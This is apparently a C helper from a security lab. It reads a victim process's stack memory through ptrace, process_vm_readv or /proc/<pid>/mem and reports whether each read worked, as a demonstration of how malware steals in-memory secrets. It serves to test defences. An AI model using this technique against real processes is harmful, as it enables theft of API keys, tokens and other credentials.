// SPDX-License-Identifier: GPL-2.0
/*
 * memread - LAB ATTACK HELPER: read another process's memory, the way malware
 * steals secrets (API keys, session tokens) held by a running program.
 *
 *   memread ptrace  <pid>   PTRACE_ATTACH, read one word from its stack, detach
 *   memread vmread  <pid>   process_vm_readv() 64 bytes from its stack
 *   memread memfile <pid>   open /proc/<pid>/mem and pread() from its stack
 *
 * Used only against the lab's own victim process (attacks/a09, a10). Prints
 * whether the read worked so the attack scripts can show the outcome.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/ptrace.h>
#include <sys/uio.h>
#include <sys/wait.h>

/* Start address of the target's [stack] mapping, from /proc/<pid>/maps. */
static unsigned long stack_addr(pid_t pid)
{
	char path[64], line[512];
	unsigned long start = 0, end;
	snprintf(path, sizeof(path), "/proc/%d/maps", pid);
	FILE *f = fopen(path, "r");
	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f))
		if (strstr(line, "[stack]") && sscanf(line, "%lx-%lx", &start, &end) == 2)
			break;
	fclose(f);
	return start;
}

int main(int argc, char **argv)
{
	if (argc != 3) {
		fprintf(stderr, "usage: %s ptrace|vmread|memfile <pid>\n", argv[0]);
		return 2;
	}
	pid_t pid = atoi(argv[2]);
	unsigned long addr = stack_addr(pid);
	unsigned char buf[64];

	if (!strcmp(argv[1], "ptrace")) {
		if (ptrace(PTRACE_ATTACH, pid, 0, 0) < 0) {
			printf("[memread] ptrace attach failed: %s\n", strerror(errno));
			return 1;
		}
		waitpid(pid, NULL, 0);
		errno = 0;
		long w = ptrace(PTRACE_PEEKDATA, pid, (void *)addr, 0);
		printf("[memread] ptrace attached to %d, read word 0x%lx (%s)\n", pid, w,
		       errno ? strerror(errno) : "ok");
		ptrace(PTRACE_DETACH, pid, 0, 0);
		return 0;
	}
	if (!strcmp(argv[1], "vmread")) {
		struct iovec local = { buf, sizeof(buf) }, remote = { (void *)addr, sizeof(buf) };
		ssize_t n = process_vm_readv(pid, &local, 1, &remote, 1, 0);
		printf("[memread] process_vm_readv from %d: %s\n", pid, n < 0 ? strerror(errno) : "read 64 bytes");
		return n < 0;
	}
	if (!strcmp(argv[1], "memfile")) {
		char path[64];
		snprintf(path, sizeof(path), "/proc/%d/mem", pid);
		int fd = open(path, O_RDONLY);
		if (fd < 0) {
			printf("[memread] open %s failed: %s\n", path, strerror(errno));
			return 1;
		}
		ssize_t n = pread(fd, buf, sizeof(buf), (off_t)addr);
		printf("[memread] /proc/%d/mem: %s\n", pid, n < 0 ? strerror(errno) : "read 64 bytes");
		close(fd);
		return n < 0;
	}
	fprintf(stderr, "unknown mode %s\n", argv[1]);
	return 2;
}
